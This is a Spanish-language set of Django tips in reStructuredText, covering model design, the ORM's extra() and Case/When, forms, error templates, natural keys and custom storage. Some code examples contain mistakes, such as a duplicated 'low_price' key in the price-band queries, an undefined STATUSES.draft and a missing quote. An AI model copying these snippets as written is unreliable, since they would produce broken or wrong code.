Django
========================================================================

.. tags:: vim, django, database, development, python

.. contents:: Relación de contenidos
    :depth: 3


Cómo obtener la fecha o *timestamp* en Django, con el *timezone* correcto
-------------------------------------------------------------------------

Si en el ``settings.py`` tenemos definido la zona horaria (lo cual es
totalmente recomendado, ``USE_TZ = True``), esta es la forma correcta de
obtener fechas y *timestamps*.

Para obtener un *timestamp*:

.. code:: python

   from django.utils import timezone

   timezone.now()

Para obtener la fecha:

.. code:: python

   from django.utils import timezone

   timezone.now().date()


Usar ``DecimalField`` para almacenar cantidades de dinero
---------------------------------------------------------

**Nunca se debe usar un campo** ``FloatField`` **para almacenar información
sobre cantidades de dinero**. Usa ``DecimalField`` mejor. Otras opciones
habituales para evitar perdidas por redondeo es usar enteros y almacenar
las cantidades como céntimos, centavos, peniques, etc.

Como representar números con comas, por ejemplo, dineritos, en Django
---------------------------------------------------------------------

La librería nativa de Django ``django.contrib.humanize`` tiene filtros
para esto:

.. code:: html

   {% load humanize %}
   {{ my_num|intcomma }}

Si no funciona, verifica que ``django.contrib.humanize`` este en la
variable ``INSTALLED_APPS`` del ``settings.py``.

Fuente: `python - Format numbers in django templates - Stack
Overflow <https://stackoverflow.com/questions/346467/format-numbers-in-django-templates>`__

Manejador de error por defecto
------------------------------

Merece la pena leer la documentación sobre los manejadores de error
predefinidos: ``page_not_found``, ``server_error``,
``permission_denied`` y ``bad_request``. Estas funciones usan por
defecto las siguientes plantillas, respectivamente: ``404.html``,
``500.html``, ``403.html``, y ``400.html``.

.. warning:: Solo se verán estas plantillas en modo de desarrollo

   Si la variable `DEBUG` está a `True`, no se muestras estas
   plantillas, sino la plantilla general de errores de Django.

Si simplemente queremos páginas de error molonas, solo hay que crear
plantillas con estos nombres en alguno de los sitios que Django usa para
buscar plantillas, es decir, lo que haya definido en la variable
``TEMPLATE_DIRS``. No hay necesidad de tocar la configuración de URL.

Hay más documentación en `Customizing Error
Views <https://docs.djangoproject.com/en/4.2/topics/http/views/#customizing-error-views>`__,
especialmente para saber que variables de contexto están disponibles.

Para errores 404, la vista por defecto es ``page_not_found()``, definida
en ``django.views.defaults``, que carga la plantilla ``404.html``. A la
plantilla se le pasan dos valores, ``request_path``, que es la URL en la
que se produjo el error, y ``exception``, que es una representación de
la Excepción original que produjo el error, por lo que contiene el
mensaje que se uso para crearla.

Aparte de esas variables, la plantilla tiene acceso al objeto
``request``, así como a cualquier valor definido en los procesadores de
contexto.

Desde Django 1.10, los errores por defecto de tipo *CSRF* usan la
plantilla ``403_csrf.html``.

Los errores de tipo 500, *server error*, se gestionan por defecto en la
vista ``server_error()``, definida también en ``django.views.defaults``.
Usa por defecto la plantilla ``500.html``. A diferencia de los errores
``4xx``, aquí no se pasa ningún parámetro, y el contexto está vacío,
para minimizar la posibilidad de un nuevo error.

Cómo hacer una formulario dinámicamente
---------------------------------------

.. note:: TL/DR Añadir o cambiar los campos definidos en el formulario
          durante la inicialización del mismo, usando el atributo
          ``fields``.

   Cada instancia de ``Form`` tiene este atributo ``fields``, que es un
   diccionario que mantiene referencias a todos los campos definidos en
   la declaración de la clase. Al ser un diccionario, puede ser
   modificado sin problemas en la llamada a ``__init__``.

Por ejemplo, supongamos que queremos añadir un campo de tipo
``Checkbox`` pero solo si al crear el formulario usamos un parámetro por
nombre ``upgrade`` a ``True``:

.. code:: python

   class PersonDetailsForm(forms.Form): 
       name = forms.CharField(max_length=100) 
       age = forms.IntegerField() 

       def __init__(self, *args, **kwargs): 
           upgrade = kwargs.pop("upgrade", False) 
           super().__init__(*args, **kwargs) 

           # Show first class option? 
           if upgrade: 
               self.fields["first_class"] = forms.BooleanField( 
                   label="Fly First Class?",
                   ) 

.. warning:: El parámetro nuevo debe ser eliminado de ``kwargs``

   El nuevo parámetro por nombre debe ser eliminado del diccionario `kwargs`
   antes de llamar a `super().__init__`.

.. note:: Si usamos la clase ``FormView``

   si usamos la CBV `FormView`, pasaríamos el parámetro sobreescribiendo
   el método `get_form_kwargs`. 

Puede usarse también para modificar los atributos de los campos
predefinidos, como el *widget* a usar o el texto de ayuda.

Fuente: El libro `Django Design Patterns and Best
Practice <https://www.packtpub.com/product/django-design-patterns-and-best-practices-second-edition/9781788831345>`__


Como resolver el problema de conflicto de nombres entre *apps*
---------------------------------------=====---------------------------

Con los cambios en Django 1.7, es obligatorio que cada ``app`` tenga una
etiqueta o *label* **única**. El valor por defecto de esta etiqueta es
el nombre del paquete, así que si tienes dos *apps* con el mismo nombre
en diferentes ramas del sistema de ficheros, dará un error (*Application
labels aren’t unique*, etc.)

La solución es sobreescribir la etiqueta por defecto, en el modelo
derivado de ``AppConfig``, en el fichero ``apps.py``:

.. code:: Python

   # foo/apps.py

   from django.apps import AppConfig

   class FooConfig(AppConfig):
       name = 'full.python.path.to.your.app.foo'
       label = 'my.foo'  # Esta es la línea importante. POr defecto sería `foo`


Fuente: `StackOverflow - How to resolve
“django.core.exceptions.ImproperlyConfigured: Application labels aren’t
unique, duplicates: foo” in Django
1.7? <https://stackoverflow.com/questions/24319558/how-to-resolve-django-core-exceptions-improperlyconfigured-application-labels>`__


Cómo enlazar a la página de un modelo en el admin
------------------------------------------------------------------------

Se puede hacer una inversión de la URL con:

.. code:: python

   reverse('admin:app_model_change', kwargs={'object_id': pk})

Donde ``app`` es la etiqueta de la app, y ``model`` el nombre del
modelo, y ``pk`` es la clave primaria del objeto.


Configurar VIM para trabajar con plantillas de Django
-----------------------------------------------------

Escribir ``:setfiletype htmldjango`` para que Vim resalte
automáticamente las plantillas Django. Si solo se quiere resaltado de
las etiquetas de Django pero no de HTML, hay que usar
``:setfiletype django``.

Fuente: `Syntax highlighting for django
templates <https://www.vim.org/scripts/script.php?script_id=1487>`__

Valores del parámetro ``on_delete`` en los campos de modelos
------------------------------------------------------------------------

Este es el comportamiento a adoptar cuando se borra un objeto de la base
de datos que está referenciado desde otra parte. Esto es parte del
estándar SQL, no de Django.

Hay 6 acciones posibles que se pueden tomar:

-  ``CASCADE``: Cuando se borra el objeto referenciado, también se
   borran todos los objetos que tienen una referencia a él. Por ejemplo,
   al borrar un artículo de un *Blog*, se borrarían también todos los
   comentarios del mismo. En SQL se usa la misma palabra clave,
   ``CASCADE``.

-  ``PROTECT``: Impide el borrado, mientras existan objetos que lo
   referencien. Habría que borrar a mano los comentarios para poder
   borrar el articulo, si seguimos con el ejemplo anterior. La palabra
   clave SQL es ``RESTRICT``.

-  ``SET_NULL``: Pone a nulo las referencias externas (Lo que exige que
   el campo acepte el valor nulo). Por ejemplo, al borrar a un usuario
   del *Blog*, dejar los comentarios hechos por él pero como comentarios
   anónimos o hechos por un usuario borrado. En SQL es igual,
   ``SET NULL``.

-  ``SET_DEFAULT``: Similar al anterior, pero en vez de nulo se usa el
   valor por defecto, si está definido. En SQL es igual,
   ``SET DEFAULT``.

-  ``SET(...)``: Similar a los dos anteriores, pero se define el valor a
   usar. Este modo no existe en el estándar SQL, es gestionado
   enteramente por Django.

-  ``DO_NOTHING``: Probablemente una muy mala idea, ya que romperá la
   integridad referencial en la base de datos. En SQL se usa
   ``NO ACTION``.

En la mayoría de los casos se podría usar ``CASCADE``, pero siempre es
recomendable pensar que caso nos viene mejor para cada clave foránea.
Las opciones ``PROTECT`` y ``SET NULL`` son las dos siguientes más
usadas. El problema de ``CASCADE`` es que puede ocasionar un borrado
masivo en cascada con un solo ``DELETE``, si hemos cometido un error en
el diseñó.

A modo de explicación adicional para el caso más complicado, el
``CASCADE``:

-  “¡No, por favor! ¡No lo hagas, te necesito!” (Que se correspondería
   con la opción ``PROTECT``.

-  “¡Pues muy bien, si no soy tuyo, no soy de nadie!” (Que se
   corresponde con ``SET_NULL``.

-  “¡Adiós, mundo cruel, si tu te vas, me voy contigo!” y a continuación
   se suicida. Corresponde con el borrado en cascada ``DELETE``.

-  “¡Pues pírate, me iré con Menganito/a!”. Equivale a ``SET_DEFAULT``,
   o ``SET(...)``.

-  “¡Me niego a aceptar la realidad! ¡Seguirá hablando contigo y
   actuando como si no hubiera pasado nada!”. Claro ejemplo de
   ``DO_NOTHING``.

Fuente: `Best practices working with Django
models <https://steelkiwi.com/blog/best-practices-working-django-models-python/>`__

Cómo hacer formularios múltiples, divididos en varias páginas
------------------------------------------------------------------------

Hay que usar una *app* externa,
`django-formtools <https://github.com/django/django-formtools/>`__.

Esta *app* solía ser parte de la distribución estándar de Django, pero a
partir de Django 1.8 se distribuye como una *app* separada. Usa la clase
```WizardView`` <https://django-formtools.readthedocs.io/en/latest/wizard.html>`__,
y el mecanismo de uso es:

-  Añadir ``formtools`` a la variable ``INSTALLED_APPS``.

-  Definimos una serie de formularios, instancias de ``Form``, uno para
   cada página del *wizard*.

-  Creamos una subclase de ``WizardView``, que especifica lo que tenemos
   que hacer cuando **todos** los formularios anteriores hayan sido
   presentados y validados.

-  Creamos plantillas para presentar los formularios. Se puede usar una
   única plantilla genérica para todos los formularios o usar plantillas
   especificas para cada uno de los formularios.

-  Apuntar la ruta que queremos para el formulario inicial al método
   ``as_view()`` de la clase derivada de ``WizardView``.

Cómo usar el método ``extra`` de los queryset para consultas avanzadas
------------------------------------------------------------------------

El método ``extra`` de los ``queryset`` nos permite realizar algunas
modificaciones en las sentencias SQL que ejecuta. En concreto nos
permite añadir campos a la cláusula ``SELECT``, o tablas y *joins* a la
cláusula ``FROM``, o condiciones a la cláusula ``ORDER BY``.

Supongamos, por ejemplo, que tenemos una tabla de productos a la venta:

.. code:: python

   class Item(Model):
       id = AutoField(primary_key=True)  # Me gusta especificar la clave
       descripcion = CharField(max_length=200)
       pvp = DecimalField(max_digits=12, decimal_places=2)
       alta = DateTimeField(auto_now_add=True)

Podemos añadir un campo calculado que nos indique si los precios son
inferiores a 5.0 (quizá queremos marcar estos productos en la página con
un icono ``low-price``, por ejemplo). Para ello, podemos añadir un campo
calculado al ``SELECT`` de la *query* usando ``extra``, como en el
siguiente ejemplo:

.. code:: python

   Item.objects.extra(select={'low_price':'pvp < 5.0'}).all()

Fuente: `Best practices working with Django
models <https://steelkiwi.com/blog/best-practices-working-django-models-python/>`__

Lo que estamos haciendo es que la sentencia SQL generada por Django pase
de esto:

.. code:: sql

   SELECT app_item.*
     FROM app_item;

a:

.. code:: sql

   SELECT app_item.*, (pvp < 5.0) AS low_price
     FROM app_item;

Podemos pasar varios campos calculados en el diccionario especificado
por el parámetro ``SELECT``, o hacer varias llamadas a extra. Por
ejemplo, si queremos clasificar los precios en tres bandas, (baratos,
por debajo de 5 euros; medios, entre 5 y 100 euros y caros, por encima
de 100 euros), podemos hacerlos así:

.. code:: python

    Item.objects.extra(select={
        'low_price':'pvp < 5.0',
        'mid_price':'pvp between 5.0 and 100.0',
        'low_price':'pvp > 100.0',
        }).all()

O:

.. code:: python

    Item.objects  \
        .extra(select={'low_price':'pvp < 5.0'})  \
        .extra(select={'mid_price':'pvp between 5.0 and 100.0'}) \
        .extra(select={'low_price':'pvp > 100.0'})  \
        .all()

El resultado debería ser el mismo en los dos casos.

Es verdad que podemos realizar este calculo de bandas de precios en un
método de la clase ``Item``, pero en ocasiones puede ser útil o
necesario que **determinadas operaciones las haga la base de datos por
nosotros**.

Obviamente también podemos pasar subconsultas como campo añadido al
select, que nos da aun más posibilidades. Por ejemplo, supongamos que en
nuestra aplicación tiene otro modelo con las puntuaciones que nuestros
clientes asignan a nuestros artículos, algo como esto:

.. code:: python

   class Score(models.Model):
       id = AutoField(primary_key=True)  # Si, ya lo sé, no hace falta...
       item = ForeignKey(Item)
       rate = SmallIntegerField()

Podemos realizar una consulta sobre artículos e incorporar la puntuación
media de cada uno, calculada directamente por el gestor de la base de
datos:

.. code:: python

   Item.objects.extra(select={
       'mean_rate':'''
           SELECT AVG(app_score.rate)
           FROM app_score
           WHERE app_score.item_id = app_item.id
           '''
       }).all()

Si quisiéramos hacerlo desde Django, con un método de la clase ``Item``,
por ejemplo, tendríamos que realizar primero una consulta para obtener
todas las puntuaciones de un artículo, y luego calcular la media.

Si lo hacemos para una consulta cuyo resultado final fueran 10
artículos, por ejemplo, se ejecutan 11 consultas SQL a la base de datos,
teniendo además que hacer el cálculo nosotros, contra una sola consulta,
y los cálculos los realiza el gestor de la base de datos por nosotros.
La diferencia en rendimiento puede ser considerable a medida que se
incremente el número de artículos.

Estás prácticas también tienen un cierto riesgo: hemos vinculado más
nuestro código al gestor de base de datos que estamos usando, con las
dependencias y peligro que eso conlleva. Si usamos extensiones
propietarias de la base de datos para realizar la consulta, aunque sea
algo tan simple como utilizar la marca de tiempo de la base de datos
(Que cada gestor se empeña en definir de forma diferente, ``sysdate`` en
Oracle, ``now()`` en postgreSQL, ``current_timestamp`` en Microsoft SQL
Server, por citar solo unos pocos ejemplos), ya tenemos un punto de
ruptura si pretendemos migrar de gestor.

En cualquier caso, es útil saber que tenemos esta capacidad, ya depende
de nosotros si queremos emplearla o no. Recuerda solo estos tres
consejos:

-  Explícito mejor que implícito (Tim Peters)

-  Los casos especiales no son tan especiales como para romper las
   reglas… Pero lo práctico vence a lo ideal (Tim Peters)

-  Un gran poder conlleva también una gran responsabilidad (Stan Lee)

Nota: El uso de extra para modificar las cláusulas ``FROM`` y ``WHERE``
está explicado, junto con muchas otras cosas interesantes, en la
documentación oficial: `Django Query Set API reference -
extra <https://docs.djangoproject.com/en/3.1/ref/models/querysets/#extra>`__.

Como hacer un CASE de base de datos usando el ORM de Django
-----------------------------------------------------------

Lo primero es saber como se usa las expresiones condicionales en SQL.
Las expresiones condicionales son una especia de mezcla entre las
sentencias ``if ... elif ... else`` y ``case``.

En SQL, la forma general de una sentencia ``Case`` es la siguiente:

.. code:: sql

   CASE
       WHEN condition1 THEN result1
       WHEN condition2 THEN result2
       WHEN conditionN THEN resultN
       ELSE result
   END;

En Django, usaremos un objeto de la clase **``When``** para incluir los
diferentes casos a considerar. Funciona de forma similar a ``.filter``,
añadiendo varias instancias de objetos ``When`` en una clase ``Case``.

Se pueden usar en filtros, anotaciones (``annotate``), agrupaciones
(``aggregations``) y actualizaciones. Funciona evaluando una serie de
condiciones, para cada fila de la tabla, y devolviendo la primera que se
resuelva correctamente.

Vamos a usar el siguiente modelo como ejemplo:

.. code:: python

   from django.db import models

   class Client(models.Model):
       REGULAR = 'R'
       GOLD = 'G'
       PLATINUM = 'P'
       ACCOUNT_TYPE_CHOICES = [
           (REGULAR, 'Regular'),
           (GOLD, 'Gold'),
           (PLATINUM, 'Platinum'),
       ]
       name = models.CharField(max_length=50)
       registered_on = models.DateField()
       account_type = models.CharField(
           max_length=1,
           choices=ACCOUNT_TYPE_CHOICES,
           default=REGULAR,
       )

Algunos ejemplos de ``When``:

.. code:: python

   from django.db.models import F, Q, When

   # String arguments refer to fields; the following two examples are equivalent:
   When(account_type=Client.GOLD, then='name')
   When(account_type=Client.GOLD, then=F('name'))

   # You can use field lookups in the condition
   from datetime import date

   When(registered_on__gt=date(2014, 1, 1),
           registered_on__lt=date(2015, 1, 1),
           then='account_type')

   # Complex conditions can be created using Q objects
   When(Q(name__startswith="John") | Q(name__startswith="Paul"),
           then='name')

   # Condition can be created using boolean expressions.
   from django.db.models import Exists, OuterRef
   non_unique_account_type = Client.objects.filter(
       account_type=OuterRef('account_type'),
   ).exclude(pk=OuterRef('pk')).values('pk')
   When(Exists(non_unique_account_type), then=Value('non unique'))

Una expresión ``Case`` usa varios objetos ``When()``, que son
evaluados por orden.Cuando uno de ellos se evalúa como verdadero, se
devolverá el valor correspondiente.

Un ejemplo:

.. code:: python

   from datetime import date, timedelta
   from django.db.models import Case, CharField, Value, When

   # Get the discount for each Client based on the account type
   Client.objects.annotate(
       discount=Case(
           When(account_type=Client.GOLD, then=Value('5%')),
           When(account_type=Client.PLATINUM, then=Value('10%')),
           default=Value('0%'),
           output_field=CharField(),
       ),
   ).values_list('name', 'discount')
   <QuerySet [('Jane Doe', '0%'), ('James Smith', '5%'), ('Jack Black', '10%')]>

La clase ``Case()`` acepta cualquier número de objetos de tipo
``When()`` como parámetros posicionales. También hay parámetros por
nombre para determinadas facilidades. Por ejemplo, ``default`` para
definir el valor a usar si ninguna de las condiciones ``When()`` evalúa
a verdadero. Si no se proporciona un valor por defecto, se devuelve
``None``.

Fuentes:

-  `Conditional
   expressions <https://docs.djangoproject.com/en/3.1/ref/models/conditional-expressions/>`__

-  `Best practices working with Django
   models <https://steelkiwi.com/blog/best-practices-working-django-models-python/>`__

-  `SQL CASE Expression <https://www.w3schools.com/sql/sql_case.asp>`__

Nomenclatura correcta de los modelos
------------------------------------

En general se recomienda usar **nombres en singular para los modelos**,
como ``Project``, ``Task``, ``Place``.

Nombres de los campos usados para enlazar modelos, como ForeignKey y otros
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Para campos que relacionan con otros modelos, como ``ForeignKey``,
``OneToOneKey``, ``ManyToMany``, hay una serie de cuestiones
importantes.

Cómo usar el atributo ``related_name``, y porqué es recomendable usarlo
-----------------------------------------------------------------------

Cunado creamos una *foreign key* en un modelo, esto crea automáticamente
un atributo **el el modelo enlazado**. Podemos indicar cual será el
nombre del atributo usando el parámetro ``related_name``. Normalmente,
es suficiente con el nombre en plural del modelo que contiene la
``ForeignKey``.

Por ejemplo:

.. code:: python

   class Owner(models.Model):
       name = CharField(max_length=128)

   class Comic(models.Model):
       owner = models.ForeignKey(Owner, related_name='comics')

Ahora las instancias de ``Owner`` tienen un atributo ``comics``, que es
un *queryset* de todos los comics que posee dicha instancia.

Si no usamos el parámetro, el atributo se crea, pero con el nombre por
defecto de ``<model>_set``, en este caso, ``comic_set``. El problema es
que se crea *mágicamente*, y puede confundir a un programador que ve que
se usa el atributo ``comic_set`` pero que no se define en ninguna parte
del código. Esto va contra el principio *Explicit is better than
implicit*, y es por lo que se recomienda el uso, para tener un nombre
**más claro y definido en el código**.

Porqué no hay que usar nunca una ``ForeignKey`` con ``unique=True``
-------------------------------------------------------------------

No tiene sentido usar esta combinación, ya que existe ``OneToOneField``
precisamente para estos casos.

Orden de los atributos y métodos declarados en un modelo.
---------------------------------------------------------

Este sería el orden recomendado:

1)  Clase ``meta``

2)  Constantes (para usar en ``choices`` y otras)

3)  Campos del modelo

4)  *Managers* personalizados, si los hubiera

5)  Definición del método ``__str__``

6)  Otros métodos especiales

7)  Definición del método ``clean``

8)  Definición del método ``save``

9)  Definición del método ``get_absolut_url``

10) Otros métodos


Desnormalización de la base de datos
------------------------------------------------------------------------

En general, hay que evitar el uso de campos o tablas desnormalizadas,
pero a veces, normalmente por razones de rendimiento, son necesarias.

Si la mayoría de la información necesita ser desnormalizada, podría ser
interesante estudiar el uso de una base de datos NoSQL. Si se
trata de solo unos pocos casos, puede ser interesante el uso del tipo
``JsonField``.


Nunca usar BooleanField con ``null`` o ``black``
------------------------------------------------------------------------

Nunca usar ``null=True`` o ``blank=True`` para campos ``BooleanField``.
En general es mejor especificar un valor por defecto que sea razonable.
Si no es posible o si fuera necesario dejar el valor vacío, usar
``NullBooleanField``.


Cómo usar el parámetro ``choices``
------------------------------------------------------------------------

Recomendaciones al usar el parámetro ``choices``:

-  Usar cadenas de texto como valores, en vez de números. Aunque quizá
   no sea la mejor opción desde el punto de vista de la eficiencia de la
   base de datos, por lo general facilita el desarrollo al tener
   opciones identificables a simple vista, por ejemplo a la hora de usar
   filtros.

-  Los valores no deberían cambiar, así que se deberían representar como
   constantes, por lo tanto, se recomienda escribirlos en mayúsculas.

-  Especificar las variantes antes de usarlas en el campo, ya sea como
   constantes externas o como constantes de la clase.

-  Si es una lista de estados, puede ayudar presentarlos en orden
   cronológico: (Por ejemplo ``nuevo``, ``en_proceso``, ``terminado``).

Puedes usar la clase ``Choices`` definida en la librería externa
`model_utils <https://django-model-utils.readthedocs.io/>`__, o si estás
en Django a partir de la versión :math:`3+`, usar enumeraciones:

.. code:: python

    from model_utils import Choices

    class Article(models.Model):
        STATUSES = Choices(
            (0, 'draft', _('draft')),
            (1, 'published', _('published'))
        )
        status = models.IntegerField(choices=STATUSES, default=STATUSES.draft)


¿Demasiadas valores booleanos en un modelo?
------------------------------------------------------------------------

Puede ser aconsejable reemplazar un conjunto de valores booleanos por un
campo de estado. Veamos el siguiente ejemplo:

.. code:: python

    class Article(models.Model):
        is_published = models.BooleanField(default=False)
        is_verified = models.BooleanField(default=False)

Si asumimos que la lógica de la aplicación es que un articulo empieza su
vida como no publicado y no verificado, luego es comprobado por un
revisor, y se marca como verificado si le da el visto bueno. Tras eso,
el editor puede publicar los artículos verificados, pasando a publicado.
El problema de este enfoque es que permite los llamados **estados
imposibles**, ya que solo hay tres estados, pero cuatro posibles
combinaciones de dos valores booleanos.

En este caso concreto, existe la posibilidad de tener un artículo
publicado pero no comprobado. En este caso, parece una mejor opción
tener un campo que acepte solo uno de los tres posibles estados:

.. code:: python

   class Article(models.Model):

       STATUSES = Choices('new', 'verified', 'published')

       status = models.IntegerField(choices=STATUSES, default=STATUSES.draft)

Obsérvese que es trivial implementar una propiedades que funciones como
en el modelo anterior, derivando su valor del estado, si tuviéramos
código que hiciera referencia a los atributos anteriores (Este ejemplo
usa el soporte para ``enum`` disponible desde Django 3.0):

.. code:: python

    from django.db import models
 
 
    class Article(models.Model):
 
        class STATUS(models.TextChoices):
            NEW = ('N', 'Nuevo)
            VERIFIED = ('V', 'Verificado')
            PUBLISHED = ('P', 'Publicado')
 
        status = models.IntegerField(choices=STATUS, default=STATUS.NEW)
 
        @property
        def is_published(self):
            return self.status == self.STATUS.PUBLISHED
 
        @property
        def is_verified(self):
            return self.status in {
                self.STATUS.VERIFIED,
                self.STATUS.PUBLISHED,
            }


No añadir nombres redundantes en los campos de un modelo
--------------------------------------------------------

A no ser que haya una buena razón, no se debe incluir información
redundante en el nombre de los campos del modelo. Por ejemplo, una tabla
``Usuario`` no debería tener un campo ``Usuario.usuario_estado``, basta
con ``Usuario.estado``. Muy rara vez vamos a referirnos a un campo de un
modelo sin que esté cualificado por la clase o por la instancia.

Los datos incorrectos NO deberían poder almacenarse en la base de datos
-----------------------------------------------------------------------

Si tiene sentido, es preferible usar ``PositiveIntegerField`` en vez de
``IntegerField``, porque así prevenimos que **datos incorrectos se
almacenen en la base de datos**. Ver Impedir estados imposibles. Por la
misma razón, hay que especificar siempre ``unique`` a ``True`` si tiene
sentido, y eliminar o reducir al mínimo los campos con ``required`` a
``False``.


Como hacer que Django trabaje con claves naturales (``natural keys``)
---------------------------------------------------------------------

Tldr: Para usar claves naturales o *natural keys*, hay que definir un
método ``natural_key`` en la clase Modelo, y un método
``get_by_natural_key`` en una clase *Manager* especializada para el
modelo.

Si tenemos un valor o conjunto de valores que forman una **clave
candidata natural**, podemos crear un índice indicando que la
combinación de valores es única. Además, es conveniente usar el concepto
de `natural_key`_ para facilitar las migraciones. Una clave natural es
una tupla de valores que identifican un registro, de forma equivalente
pero alternativa a una clave primaria.

Para usarlo, debemos definir un gestor (``models.Manager``)
personalizado, y este gestor debe implementar una función
``get_by_natural_key``, que aceptará como parámetros los campos que
forman la clave natural. Supongamos que queremos usar como clave natural
el nombre y apellidos de una persona, podríamos hacer algo como:

.. code:: py

   class PersonManager(models.Manager):
       def get_by_natural_key(self, first_name, last_name):
           return self.get(first_name=first_name, last_name=last_name)

   class Person(models.Model):

       class Meta:
           constraints = [
               models.UniqueConstraint(
                   fields=["first_name", "last_name"],
                   name="unique_first_last_name",
               ),
           ]

       first_name = models.CharField(max_length=100)
       last_name = models.CharField(max_length=100)
       birthdate = models.DateField()

       objects = PersonManager()

       def natural_key(self):
           '''Se debe devolver una tupla con los valores de la clave
           natural, en el mismo orden es que las espera
           el método `get_by_natural_key` del Manager.
           '''
           return (self.first_name, self.last_name)

Al exportar, donde antes se usaría la clave primaria, ahora se usa la
clave natural:

.. code:: javascript

    ...
    {
        "pk": 1,
        "model": "store.book",
        "fields": {"name": "Mostly Harmless", "author": ["Douglas", "Adams"]},
    }
    ...

Cuando fuéramos a cargar este libro, Django usará el método
``get_by_natural_key`` con los parámetros ``["Douglas", "Adams"]`` para
localizar el autor, en vez de la clave primaria.

Además, tenemos que definir, en la propia clase del modelo, un método
que se debe llamar ``natural_key``, que debe devolver siempre una tupla
con los valores de la clave natural. En nuestro caso, una tupla con los
apellidos y nombre de la persona. De esta forma, cuando se llame a la
función ``serializers.serialize()``, se puede indicar el parámetro
``use_natural_foreign_keys=True`` o ``use_natural_primary_keys=True``.

Cuando especificamos ``use_natural_foreign_keys=True``, Django usará el
método ``natural_key()`` para serializar cualquier referencia como
clave foránea a objetos de la clase del modelo, en este caso,
``Person``.

Cuando especificamos ``use_natural_primary_keys=True``, Django **no**
proporcionara la clave primaria en los datos serializados, ya que esta
puede ser calculada a partir de los valores del objeto durante la
deserialización.

Fuentes:

- `Serializing Django objects`_ - *Django documentation*


Cómo obtener el primer/último elemento de un modelo
---------------------------------------------------

Se puede usar el método
``ModelName.objects.earliest('created'/'earliest')`` en vez de usar
``order_by('created')[0]``. Ademas, se puede definir el campo
``get_latest_by`` en la clase ``Meta``, con lo cual podemos usar los
métodos ``latest`` y ``earliest`` sin necesidad de especificar los
campos por los que se realiza la ordenación.

Hay que tener cuidado porque tanto el método ``latest`` como
``earliest`` pueden devolver una excepción ``DoesNotExist``, en caso de
que la tabla estuviera vacía.

Nunca calcular el tamaño de un ``queryset`` con ``len``
-------------------------------------------------------

Nunca hay que usar ``len`` para calcular el numero de resultados de un
*queryset*; es preferible usar el método ``count``. El primer método
funciona, pero es mucho más costoso, porque implica ejecutar la
consulta, traerse **todos** los datos de la base de datos a memoria,
transformarlos a instancias de la clase apropiado, y luego contarlos. El
segundo método simplemente realiza la misma consulta a la base de datos
pero con ``SELECT COUNT(*) ...``, con lo que la base de datos hace todo
el trabajo por nosotros.

Si el número de elementos del *queryset* es elevado, la diferencia en
tiempo puede ser de varios ordenes de magnitud.

No usar munca ``if queryset``, es una mala idea
-----------------------------------------------

Nunca hay que usar una variable de tipo ``queryset`` como un booleano
directamente, es preferible usar ``queryset.exists()``. La razón es más
o menos la misma que en la nota anterior, es preferible que la base de
datos realice la consulta usando la sentencia ``EXISTS``, mucho más
rápido y más barato.

Considera usar el campo ``help_text`` como documentación
--------------------------------------------------------

Usar el campo ``help_text`` como parte de la documentación resulta muy
útil, ya que es accesible tanto para desarrolladores como para
administradores (Si usas el ``admin``).

No usar ``null=true`` a menos que realmente lo necesites
--------------------------------------------------------

-  ``null=True`` indica que la base de datos aceptará ``NULL``.

-  ``blank=True`` solo se usa en los formularios derivados
   automáticamente de este modelo, para saber si la validación debe
   comprobar que no falte el campo. En caso de que sea verdadero, el
   formulario considera valido los datos aunque no este definido ningún
   valor para este campo. **No tiene nada que ver con la base de
   datos**.

Para campos de texto, se recomienda usar como valor por defecto la
cadena de texto vacía: ``''``, y **no permitir el uso de ``NULL`` en la
base de datos**. De este manera, solo hay una forma posible de almacenar
que no tenemos datos para ese campo. *In the face of ambiguity, refuse
the temptation to guess*.

Cómo leer los valores pasados como parámetros en una URL
--------------------------------------------------------

Se usa el pseudo-diccionario ``GET``. Por ejemplo, si la URL era
``/search/?q=haha``, entonces se puede obtener el valor con:

.. code:: python

   request.GET.get('q', '')

Usar listas explicitas de campos
--------------------------------

Usar la opción ``fields`` de la clase ``Meta``, mejor que ``exclude``,
en un ``ModelForm``. De está forma estamos siendo explícitos en lo que
respecta a los campos que usará el formulario. Por la misma razón, no
usar nunca el valor especial ``__all__``.

No almacenar todos los ficheros subidos por usuario en la misma carpeta
-----------------------------------------------------------------------

Almacenar muchos ficheros en una misma carpeta es generalmente una mala
idea. Como el sistema necesita realizar una búsqueda para encontrar las
entrada en el directorio, esto significa que cuantas más entradas hay,
mas se tarda. Esto hace que el acceso sea más lento. Además, algunos
S.O. imponen un límite máximo al numero de entradas dentro de una
carpeta. Podemos evitar todos estos problemas usando, por ejemplo la
fecha de subida:

.. code:: python

   def get_upload_path(instance, filename):
       _now = now().date().strftime("%Y/%m/%d")
       return os.path.join('account/avatars/', _now, filename)

   class User(AbstractUser):
       avatar = models.ImageField(blank=True, upload_to=get_upload_path)

Cómo usar gestores personalizados (*Custom Manager*)
----------------------------------------------------

Podemos sacar funcionalidad de la clase modelo y ponerla en el gestor de
la clase. Esto simplifica la clase y permite reutilizar mejor el código.

Por ejemplo, podemos crear un gestor personalizado para una clase que
nos devuelva el *queryset* por defecto con un atributo aplicado (Usando
``anotate``) que lleve la cuenta de los registros en la base de datos:

.. code:: python

   class CustomManager(models.Manager):

       def with_comments_counter(self):
           return self.get_queryset().annotate(comments_count=Count('comment_set'))

Ahora podemos hacer:

.. code:: python

   posts = Post.objects.with_comments_counter()
   posts[0].comments_count

Como devolvemos un *queryset*, los resultados se pueden encadenar:

.. code:: python

   posts = Post.objects.with_comments_counter().filter(title__icontains='starman')
   posts[0].comments_count 

Source:
https://steelkiwi.com/blog/best-practices-working-django-models-python/

Cómo escribir un sistema de almacenamiento propio
-------------------------------------------------

Source: https://docs.djangoproject.com/en/3.2/howto/custom-file-storage/

Si se necesita porporcionar un almacanmiento de archivos
personalizado, por ejemplo, para almacenar los ficheros en un CDN
remoto, que es un caso comúm, se puede hacer fácilmente, siguiendo los
siguientes pasos:

- Tu implementación de un almacenamiento personalizado **debe derivar de
  ``django.core.files.storage.Storage``**:

.. code:: python

   from django.core.files.storage import Storage

   class MyStorage(Storage):
       ...

- Django debe ser capaz de instanciar esta clase **sin necesidad de
  ningún parámetro**. En caso necesario, lo recomendado es que lea esos
  valores desde el fichero de configuración.

.. code:: python

   from django.conf import settings
   from django.core.files.storage import Storage

   class MyStorage(Storage):
       def __init__(self, option=None):
           if not option:
               option = settings.CUSTOM_STORAGE_OPTIONS
           ...

